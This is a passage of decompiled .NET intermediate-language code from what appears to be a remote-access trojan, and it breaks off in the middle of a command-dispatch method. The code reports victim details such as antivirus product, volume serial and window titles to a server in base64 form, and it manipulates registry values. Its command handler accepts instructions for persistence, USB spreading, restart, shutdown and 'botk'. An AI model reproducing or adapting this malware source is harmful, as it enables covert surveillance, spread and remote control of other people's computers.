          IL_0226:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(bool)
          IL_022b:  stelem.ref
          IL_022c:  dup
          IL_022d:  ldc.i4.s   12
          IL_022f:  ldstr      "\r\n"
          IL_0234:  stelem.ref
          IL_0235:  dup
          IL_0236:  ldc.i4.s   13
          IL_0238:  ldsfld     bool j.OK::Isu
          IL_023d:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(bool)
          IL_0242:  stelem.ref
          IL_0243:  dup
          IL_0244:  ldc.i4.s   14
          IL_0246:  ldstr      "\r\n"
          IL_024b:  stelem.ref
          IL_024c:  dup
          IL_024d:  ldc.i4.s   15
          IL_024f:  ldsfld     bool j.OK::BD
          IL_0254:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(bool)
          IL_0259:  stelem.ref
          IL_025a:  call       string [mscorlib]System.String::Concat(string[])
          IL_025f:  stloc.s    str
          IL_0261:  ldstr      "inf"
          IL_0266:  ldsfld     string j.OK::Y
          IL_026b:  ldloca.s   str
          IL_026d:  call       string j.OK::ENB(string&)
          IL_0272:  call       string [mscorlib]System.String::Concat(string,
                                                                      string,
                                                                      string)
          IL_0277:  call       bool j.OK::Send(string)
          IL_027c:  pop
          IL_027d:  leave.s    IL_02a1

        }  // end .try
        catch [mscorlib]System.Exception 
        {
          IL_027f:  dup
          IL_0280:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_0285:  stloc.s    exception8
          IL_0287:  nop
          IL_0288:  ldloc.s    exception8
          IL_028a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_028f:  nop
          IL_0290:  ldloc.s    exception8
          IL_0292:  stloc.s    exception4
          IL_0294:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_0299:  nop
          IL_029a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_029f:  leave.s    IL_02a1

        }  // end handler
        IL_02a1:  nop
        IL_02a2:  leave.s    IL_02cc

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_02a4:  dup
        IL_02a5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_02aa:  stloc.s    exception9
        IL_02ac:  nop
        IL_02ad:  ldloc.s    exception9
        IL_02af:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_02b4:  nop
        IL_02b5:  ldloc.s    exception9
        IL_02b7:  stloc.s    exception5
        IL_02b9:  ldc.i4.0
        IL_02ba:  stsfld     bool j.OK::Cn
        IL_02bf:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_02c4:  nop
        IL_02c5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_02ca:  leave.s    IL_02cc

      }  // end handler
      IL_02cc:  nop
      IL_02cd:  leave.s    IL_02d8

    }  // end .try
    finally
    {
      IL_02cf:  ldloc.2
      IL_02d0:  call       void [mscorlib]System.Threading.Monitor::Exit(object)
      IL_02d5:  nop
      IL_02d6:  nop
      IL_02d7:  endfinally
    }  // end handler
    IL_02d8:  nop
    IL_02d9:  ldsfld     bool j.OK::Cn
    IL_02de:  stloc.0
    IL_02df:  br.s       IL_02e1

    IL_02e1:  ldloc.0
    IL_02e2:  ret
  } // end of method OK::connect

  .method public static string  DEB(string& s) cil managed
  {
    // Code size       21 (0x15)
    .maxstack  1
    .locals init ([0] string DEB,
             [1] uint8[] V_1)
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  ldind.ref
    IL_0003:  call       uint8[] [mscorlib]System.Convert::FromBase64String(string)
    IL_0008:  stloc.1
    IL_0009:  ldloca.s   V_1
    IL_000b:  call       string j.OK::BS(uint8[]&)
    IL_0010:  stloc.0
    IL_0011:  br.s       IL_0013

    IL_0013:  ldloc.0
    IL_0014:  ret
  } // end of method OK::DEB

  .method public static void  DLV(string n) cil managed
  {
    // Code size       79 (0x4f)
    .maxstack  3
    .locals init ([0] class [mscorlib]System.Exception exception1,
             [1] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0007:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_000c:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_0011:  ldstr      "Software\\"
      IL_0016:  ldsfld     string j.OK::RG
      IL_001b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0020:  ldc.i4.1
      IL_0021:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_0026:  ldarg.0
      IL_0027:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::DeleteValue(string)
      IL_002c:  nop
      IL_002d:  leave.s    IL_004d

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_002f:  dup
      IL_0030:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0035:  stloc.0
      IL_0036:  nop
      IL_0037:  ldloc.0
      IL_0038:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_003d:  nop
      IL_003e:  ldloc.0
      IL_003f:  stloc.1
      IL_0040:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0045:  nop
      IL_0046:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_004b:  leave.s    IL_004d

    }  // end handler
    IL_004d:  nop
    IL_004e:  ret
  } // end of method OK::DLV

  .method public static void  ED() cil managed
  {
    // Code size       9 (0x9)
    .maxstack  8
    IL_0000:  nop
    IL_0001:  ldc.i4.0
    IL_0002:  call       void j.OK::pr(int32)
    IL_0007:  nop
    IL_0008:  ret
  } // end of method OK::ED

  .method public static string  ENB(string& s) cil managed
  {
    // Code size       17 (0x11)
    .maxstack  1
    .locals init ([0] string ENB)
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  call       uint8[] j.OK::SB(string&)
    IL_0007:  call       string [mscorlib]System.Convert::ToBase64String(uint8[])
    IL_000c:  stloc.0
    IL_000d:  br.s       IL_000f

    IL_000f:  ldloc.0
    IL_0010:  ret
  } // end of method OK::ENB

  .method public static pinvokeimpl("user32.dll" nomangle ansi lasterr winapi) 
          native int  GetForegroundWindow() cil managed preservesig
  {
  }
  .method private static pinvokeimpl("kernel32" as "GetVolumeInformationA" nomangle ansi lasterr winapi) 
          int32  GetVolumeInformation(string&  marshal( byvalstr) lpRootPathName,
                                      string&  marshal( byvalstr) lpVolumeNameBuffer,
                                      int32 nVolumeNameSize,
                                      int32& lpVolumeSerialNumber,
                                      int32& lpMaximumComponentLength,
                                      int32& lpFileSystemFlags,
                                      string&  marshal( byvalstr) lpFileSystemNameBuffer,
                                      int32 nFileSystemNameSize) cil managed preservesig
  {
  }
  .method public static pinvokeimpl("user32.dll" as "GetWindowTextA" nomangle ansi lasterr winapi) 
          int32  GetWindowText(native int hWnd,
                               string&  marshal( byvalstr) WinTitle,
                               int32 MaxLength) cil managed preservesig
  {
  }
  .method public static string  GetAntiVirus() cil managed
  {
    // Code size       458 (0x1ca)
    .maxstack  7
    .locals init ([0] string GetAntiVirus,
             [1] string AV,
             [2] int32 fir,
             [3] int32 Sec,
             [4] int32 Thr,
             [5] object obj4,
             [6] object objectValue,
             [7] object[] arguments,
             [8] bool[] copyBack,
             [9] object Obf,
             [10] class [mscorlib]System.Collections.IEnumerator enumerator,
             [11] bool V_11,
             [12] object 'instance',
             [13] bool V_13,
             [14] bool V_14,
             [15] int32 V_15,
             [16] class [mscorlib]System.Exception ex,
             [17] bool V_17)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  nop
      IL_0003:  ldc.i4.1
      IL_0004:  stloc.s    Thr
      IL_0006:  ldstr      "Select * From AntiVirusProduct"
      IL_000b:  stloc.s    obj4
      IL_000d:  nop
      IL_000e:  ldc.i4.2
      IL_000f:  stloc.s    Thr
      IL_0011:  ldstr      "winmgmts:\\\\.\\root\\SecurityCenter2"
      IL_0016:  ldnull
      IL_0017:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::GetObject(string,
                                                                                                      string)
      IL_001c:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0021:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0026:  stloc.s    objectValue
      IL_0028:  nop
      IL_0029:  ldc.i4.3
      IL_002a:  stloc.s    Thr
      IL_002c:  ldc.i4.1
      IL_002d:  newarr     [mscorlib]System.Object
      IL_0032:  dup
      IL_0033:  ldc.i4.0
      IL_0034:  ldloc.s    obj4
      IL_0036:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_003b:  stelem.ref
      IL_003c:  stloc.s    arguments
      IL_003e:  ldc.i4.1
      IL_003f:  newarr     [mscorlib]System.Boolean
      IL_0044:  dup
      IL_0045:  ldc.i4.0
      IL_0046:  ldc.i4.1
      IL_0047:  stelem.i1
      IL_0048:  stloc.s    copyBack
      IL_004a:  ldloc.s    copyBack
      IL_004c:  ldc.i4.0
      IL_004d:  ldelem.u1
      IL_004e:  stloc.s    V_11
      IL_0050:  ldloc.s    V_11
      IL_0052:  brfalse.s  IL_0065

      IL_0054:  ldloc.s    arguments
      IL_0056:  ldc.i4.0
      IL_0057:  ldelem.ref
      IL_0058:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_005d:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0062:  stloc.s    obj4
      IL_0064:  nop
      IL_0065:  nop
      IL_0066:  ldloc.s    objectValue
      IL_0068:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_006d:  ldnull
      IL_006e:  ldstr      "ExecQuery"
      IL_0073:  ldloc.s    arguments
      IL_0075:  ldnull
      IL_0076:  ldnull
      IL_0077:  ldloc.s    copyBack
      IL_0079:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateGet(object,
                                                                                                                        class [mscorlib]System.Type,
                                                                                                                        string,
                                                                                                                        object[],
                                                                                                                        string[],
                                                                                                                        class [mscorlib]System.Type[],
                                                                                                                        bool[])
      IL_007e:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0083:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0088:  stloc.s    Obf
      IL_008a:  nop
      IL_008b:  ldc.i4.4
      IL_008c:  stloc.s    Thr
      IL_008e:  ldloc.s    Obf
      IL_0090:  castclass  [mscorlib]System.Collections.IEnumerable
      IL_0095:  callvirt   instance class [mscorlib]System.Collections.IEnumerator [mscorlib]System.Collections.IEnumerable::GetEnumerator()
      IL_009a:  stloc.s    enumerator
      IL_009c:  br.s       IL_00e3

      IL_009e:  ldloc.s    enumerator
      IL_00a0:  callvirt   instance object [mscorlib]System.Collections.IEnumerator::get_Current()
      IL_00a5:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_00aa:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_00af:  stloc.s    'instance'
      IL_00b1:  nop
      IL_00b2:  ldc.i4.1
      IL_00b3:  stloc.3
      IL_00b4:  nop
      IL_00b5:  ldc.i4.6
      IL_00b6:  stloc.s    Thr
      IL_00b8:  ldloc.s    'instance'
      IL_00ba:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_00bf:  ldnull
      IL_00c0:  ldstr      "displayName"
      IL_00c5:  ldc.i4.0
      IL_00c6:  newarr     [mscorlib]System.Object
      IL_00cb:  ldnull
      IL_00cc:  ldnull
      IL_00cd:  ldnull
      IL_00ce:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateGet(object,
                                                                                                                        class [mscorlib]System.Type,
                                                                                                                        string,
                                                                                                                        object[],
                                                                                                                        string[],
                                                                                                                        class [mscorlib]System.Type[],
                                                                                                                        bool[])
      IL_00d3:  callvirt   instance string [mscorlib]System.Object::ToString()
      IL_00d8:  stloc.1
      IL_00d9:  leave      IL_01b7

      IL_00de:  nop
      IL_00df:  ldc.i4.7
      IL_00e0:  stloc.s    Thr
      IL_00e2:  nop
      IL_00e3:  ldloc.s    enumerator
      IL_00e5:  callvirt   instance bool [mscorlib]System.Collections.IEnumerator::MoveNext()
      IL_00ea:  stloc.s    V_13
      IL_00ec:  ldloc.s    V_13
      IL_00ee:  brtrue.s   IL_009e

      IL_00f0:  ldloc.s    enumerator
      IL_00f2:  isinst     [mscorlib]System.IDisposable
      IL_00f7:  ldnull
      IL_00f8:  cgt.un
      IL_00fa:  stloc.s    V_14
      IL_00fc:  ldloc.s    V_14
      IL_00fe:  brfalse.s  IL_010e

      IL_0100:  ldloc.s    enumerator
      IL_0102:  isinst     [mscorlib]System.IDisposable
      IL_0107:  callvirt   instance void [mscorlib]System.IDisposable::Dispose()
      IL_010c:  nop
      IL_010d:  nop
      IL_010e:  nop
      IL_010f:  nop
      IL_0110:  ldc.i4.8
      IL_0111:  stloc.s    Thr
      IL_0113:  ldstr      "No AV"
      IL_0118:  stloc.1
      IL_0119:  leave      IL_01b7

      IL_011e:  nop
      IL_011f:  ldc.i4.0
      IL_0120:  stloc.2
      IL_0121:  nop
      IL_0122:  ldloc.2
      IL_0123:  ldc.i4.1
      IL_0124:  add.ovf
      IL_0125:  stloc.s    V_15
      IL_0127:  ldloc.s    V_15
      IL_0129:  ldc.i4.1
      IL_012a:  sub
      IL_012b:  switch     ( 
                            IL_0156,
                            IL_015c,
                            IL_0162,
                            IL_0168,
                            IL_016e,
                            IL_0174,
                            IL_017a,
                            IL_0180,
                            IL_0183)
      IL_0154:  br.s       IL_0186

      IL_0156:  nop
      IL_0157:  br         IL_0002

      IL_015c:  nop
      IL_015d:  br         IL_000d

      IL_0162:  nop
      IL_0163:  br         IL_0028

      IL_0168:  nop
      IL_0169:  br         IL_008a

      IL_016e:  nop
      IL_016f:  br         IL_00b1

      IL_0174:  nop
      IL_0175:  br         IL_00b4

      IL_017a:  nop
      IL_017b:  br         IL_00de

      IL_0180:  nop
      IL_0181:  br.s       IL_010f

      IL_0183:  nop
      IL_0184:  leave.s    IL_01b7

      IL_0186:  nop
      IL_0187:  leave.s    IL_01b6

      IL_0189:  nop
      IL_018a:  ldloc.s    Thr
      IL_018c:  stloc.2
      IL_018d:  nop
      IL_018e:  ldloc.3
      IL_018f:  brfalse.s  IL_0199

      IL_0191:  br.s       IL_0193

      IL_0193:  ldloc.3
      IL_0194:  ldc.i4.1
      IL_0195:  beq.s      IL_019c

      IL_0197:  br.s       IL_01a2

      IL_0199:  nop
      IL_019a:  leave.s    IL_01b6

      IL_019c:  nop
      IL_019d:  br         IL_011e

      IL_01a2:  nop
      IL_01a3:  leave.s    IL_01b5

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01a5:  dup
      IL_01a6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01ab:  stloc.s    ex
      IL_01ad:  nop
      IL_01ae:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01b3:  leave.s    IL_0189

    }  // end handler
    IL_01b5:  nop
    IL_01b6:  nop
    IL_01b7:  nop
    IL_01b8:  ldloc.2
    IL_01b9:  ldc.i4.0
    IL_01ba:  cgt.un
    IL_01bc:  stloc.s    V_17
    IL_01be:  ldloc.s    V_17
    IL_01c0:  brfalse.s  IL_01c3

    IL_01c2:  nop
    IL_01c3:  nop
    IL_01c4:  ldloc.1
    IL_01c5:  stloc.0
    IL_01c6:  br.s       IL_01c8

    IL_01c8:  ldloc.0
    IL_01c9:  ret
  } // end of method OK::GetAntiVirus

  .method public static pinvokeimpl("user32.dll" as "GetWindowTextLengthA" nomangle ansi lasterr winapi) 
          int32  GetWindowTextLength(int64 hwnd) cil managed preservesig
  {
  }
  .method public static object  GTV(string n,
                                    object 'ret') cil managed
  {
    // Code size       106 (0x6a)
    .maxstack  3
    .locals init ([0] object GTV,
             [1] object obj2,
             [2] class [mscorlib]System.Exception exception1,
             [3] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0007:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_000c:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_0011:  ldstr      "Software\\"
      IL_0016:  ldsfld     string j.OK::RG
      IL_001b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0020:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string)
      IL_0025:  ldarg.0
      IL_0026:  ldarg.1
      IL_0027:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_002c:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0031:  callvirt   instance object [mscorlib]Microsoft.Win32.RegistryKey::GetValue(string,
                                                                                           object)
      IL_0036:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_003b:  stloc.1
      IL_003c:  leave.s    IL_0063

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_003e:  dup
      IL_003f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0044:  stloc.2
      IL_0045:  nop
      IL_0046:  ldloc.2
      IL_0047:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_004c:  nop
      IL_004d:  ldloc.2
      IL_004e:  stloc.3
      IL_004f:  ldarg.1
      IL_0050:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0055:  stloc.1
      IL_0056:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_005b:  nop
      IL_005c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0061:  leave.s    IL_0063

    }  // end handler
    IL_0063:  nop
    IL_0064:  ldloc.1
    IL_0065:  stloc.0
    IL_0066:  br.s       IL_0068

    IL_0068:  ldloc.0
    IL_0069:  ret
  } // end of method OK::GTV

  .method public static string  HWD() cil managed
  {
    // Code size       111 (0x6f)
    .maxstack  8
    .locals init ([0] string HWD,
             [1] string str,
             [2] int32 num,
             [3] string lpVolumeNameBuffer,
             [4] int32 lpMaximumComponentLength,
             [5] int32 lpFileSystemFlags,
             [6] string lpFileSystemNameBuffer,
             [7] string V_7,
             [8] class [mscorlib]System.Exception exception1,
             [9] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldnull
      IL_0003:  stloc.3
      IL_0004:  ldc.i4.0
      IL_0005:  stloc.s    lpMaximumComponentLength
      IL_0007:  ldc.i4.0
      IL_0008:  stloc.s    lpFileSystemFlags
      IL_000a:  ldnull
      IL_000b:  stloc.s    lpFileSystemNameBuffer
      IL_000d:  ldstr      "SystemDrive"
      IL_0012:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_0017:  ldstr      "\\"
      IL_001c:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0021:  stloc.s    V_7
      IL_0023:  ldloca.s   V_7
      IL_0025:  ldloca.s   lpVolumeNameBuffer
      IL_0027:  ldc.i4.0
      IL_0028:  ldloca.s   num
      IL_002a:  ldloca.s   lpMaximumComponentLength
      IL_002c:  ldloca.s   lpFileSystemFlags
      IL_002e:  ldloca.s   lpFileSystemNameBuffer
      IL_0030:  ldc.i4.0
      IL_0031:  call       int32 j.OK::GetVolumeInformation(string&,
                                                            string&,
                                                            int32,
                                                            int32&,
                                                            int32&,
                                                            int32&,
                                                            string&,
                                                            int32)
      IL_0036:  pop
      IL_0037:  ldloc.2
      IL_0038:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Conversion::Hex(int32)
      IL_003d:  stloc.1
      IL_003e:  leave.s    IL_0068

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0040:  dup
      IL_0041:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0046:  stloc.s    exception1
      IL_0048:  nop
      IL_0049:  ldloc.s    exception1
      IL_004b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0050:  nop
      IL_0051:  ldloc.s    exception1
      IL_0053:  stloc.s    exception
      IL_0055:  ldstr      "ERR"
      IL_005a:  stloc.1
      IL_005b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0060:  nop
      IL_0061:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0066:  leave.s    IL_0068

    }  // end handler
    IL_0068:  nop
    IL_0069:  ldloc.1
    IL_006a:  stloc.0
    IL_006b:  br.s       IL_006d

    IL_006d:  ldloc.0
    IL_006e:  ret
  } // end of method OK::HWD

  .method public static void  Ind(uint8[] b) cil managed noinlining nooptimization
  {
    // Code size       3845 (0xf05)
    .maxstack  10
    .locals init ([0] string[] strArray,
             [1] uint8[] buffer,
             [2] string str4,
             [3] class [System]System.Net.WebClient client,
             [4] string path,
             [5] uint8[] bytes,
             [6] class [System]System.Net.WebClient client2,
             [7] string fileName,
             [8] uint32 V_8,
             [9] string V_9,
             [10] bool V_10,
             [11] bool V_11,
             [12] class [mscorlib]System.IO.MemoryStream 'stream',
             [13] int32 length,
             [14] class [mscorlib]System.Exception exception1,
             [15] class [mscorlib]System.Exception exception,
             [16] class [mscorlib]System.Exception exception10,
             [17] class [mscorlib]System.Exception exception2,
             [18] class [mscorlib]System.Exception exception11,
             [19] class [mscorlib]System.Exception exception3,
             [20] uint8[] t,
             [21] bool V_21,
             [22] object objectValue,
             [23] bool V_23,
             [24] class [mscorlib]System.IO.MemoryStream stream2,
             [25] int32 offset,
             [26] bool V_26,
             [27] uint8[] buffer3,
             [28] bool V_28,
             [29] object 'instance',
             [30] bool V_30,
             [31] class [mscorlib]System.IO.MemoryStream stream3,
             [32] int32 num3,
             [33] string V_33,
             [34] valuetype [System.Drawing]System.Drawing.Rectangle bounds,
             [35] class [System.Drawing]System.Drawing.Bitmap image,
             [36] class [System.Drawing]System.Drawing.Graphics g,
             [37] valuetype [System.Drawing]System.Drawing.Size blockRegionSize,
             [38] class [System.Drawing]System.Drawing.Bitmap bitmap2,
             [39] class [mscorlib]System.IO.MemoryStream stream4,
             [40] class [mscorlib]System.IO.MemoryStream stream5,
             [41] string str2,
             [42] valuetype [System.Drawing]System.Drawing.Rectangle V_42,
             [43] class [mscorlib]System.Exception exception12,
             [44] class [mscorlib]System.Exception exception4,
             [45] bool V_45,
             [46] string V_46,
             [47] bool V_47,
             [48] bool V_48,
             [49] class [mscorlib]System.IO.MemoryStream stream6,
             [50] int32 num4,
             [51] class [mscorlib]System.Exception exception13,
             [52] class [mscorlib]System.Exception exception5,
             [53] class [mscorlib]System.Exception exception14,
             [54] class [mscorlib]System.Exception exception6,
             [55] class [mscorlib]System.Exception exception15,
             [56] class [mscorlib]System.Exception exception7,
             [57] bool V_57,
             [58] object[] arguments,
             [59] bool[] copyBack,
             [60] bool V_60,
             [61] int32 num5,
             [62] bool V_62,
             [63] bool V_63,
             [64] bool V_64,
             [65] bool V_65,
             [66] class [mscorlib]System.IO.MemoryStream stream7,
             [67] int32 num6,
             [68] class [mscorlib]System.Exception exception16,
             [69] class [mscorlib]System.Exception exception8,
             [70] bool V_70,
             [71] class [mscorlib]System.Exception exception17,
             [72] class [mscorlib]System.Exception exception9)
    IL_0000:  nop
    IL_0001:  ldarga.s   b
    IL_0003:  call       string j.OK::BS(uint8[]&)
    IL_0008:  ldsfld     string j.OK::Y
    IL_000d:  ldc.i4.m1
    IL_000e:  ldc.i4.0
    IL_000f:  call       string[] [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Split(string,
                                                                                              string,
                                                                                              int32,
                                                                                              valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.CompareMethod)
    IL_0014:  stloc.0
    .try
    {
      IL_0015:  nop
      IL_0016:  ldloc.0
      IL_0017:  ldc.i4.0
      IL_0018:  ldelem.ref
      IL_0019:  stloc.2
      IL_001a:  nop
      IL_001b:  ldloc.2
      IL_001c:  call       uint32 '<PrivateImplementationDetails>'::ComputeStringHash(string)
      IL_0021:  stloc.s    V_8
      IL_0023:  ldloc.s    V_8
      IL_0025:  ldc.i4     0x9dd9ccb2
      IL_002a:  bgt.un.s   IL_006d

      IL_002c:  ldloc.s    V_8
      IL_002e:  ldc.i4     0x4531c525
      IL_0033:  bgt.un.s   IL_0054

      IL_0035:  ldloc.s    V_8
      IL_0037:  ldc.i4     0x433cfaf2
      IL_003c:  beq        IL_012c

      IL_0041:  br.s       IL_0043

      IL_0043:  ldloc.s    V_8
      IL_0045:  ldc.i4     0x4531c525
      IL_004a:  beq        IL_0119

      IL_004f:  br         IL_027d

      IL_0054:  ldloc.s    V_8
      IL_0056:  ldc.i4     0x7a5d43c2
      IL_005b:  beq.s      IL_00d7

      IL_005d:  br.s       IL_005f

      IL_005f:  ldloc.s    V_8
      IL_0061:  ldc.i4     0x9dd9ccb2
      IL_0066:  beq.s      IL_00c1

      IL_0068:  br         IL_027d

      IL_006d:  ldloc.s    V_8
      IL_006f:  ldc.i4     0xe981ed0f
      IL_0074:  bgt.un.s   IL_008f

      IL_0076:  ldloc.s    V_8
      IL_0078:  ldc.i4     0xe09dd725
      IL_007d:  beq.s      IL_00ab

      IL_007f:  br.s       IL_0081

      IL_0081:  ldloc.s    V_8
      IL_0083:  ldc.i4     0xe981ed0f
      IL_0088:  beq.s      IL_0103

      IL_008a:  br         IL_027d

      IL_008f:  ldloc.s    V_8
      IL_0091:  ldc.i4     0xef3e349a
      IL_0096:  beq        IL_013f

      IL_009b:  br.s       IL_009d

      IL_009d:  ldloc.s    V_8
      IL_009f:  ldc.i4     0xf9206bde
      IL_00a4:  beq.s      IL_00ed

      IL_00a6:  br         IL_027d

      IL_00ab:  ldloc.2
      IL_00ac:  ldstr      "persis"
      IL_00b1:  ldc.i4.0
      IL_00b2:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_00b7:  brfalse    IL_0155

      IL_00bc:  br         IL_027d

      IL_00c1:  ldloc.2
      IL_00c2:  ldstr      "spreadusbme"
      IL_00c7:  ldc.i4.0
      IL_00c8:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_00cd:  brfalse    IL_0161

      IL_00d2:  br         IL_027d

      IL_00d7:  ldloc.2
      IL_00d8:  ldstr      "restartme"
      IL_00dd:  ldc.i4.0
      IL_00de:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_00e3:  brfalse    IL_016d

      IL_00e8:  br         IL_027d

      IL_00ed:  ldloc.2
      IL_00ee:  ldstr      "shutdowm"
      IL_00f3:  ldc.i4.0
      IL_00f4:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_00f9:  brfalse    IL_0181

      IL_00fe:  br         IL_027d

      IL_0103:  ldloc.2
      IL_0104:  ldstr      "botk"
      IL_0109:  ldc.i4.0
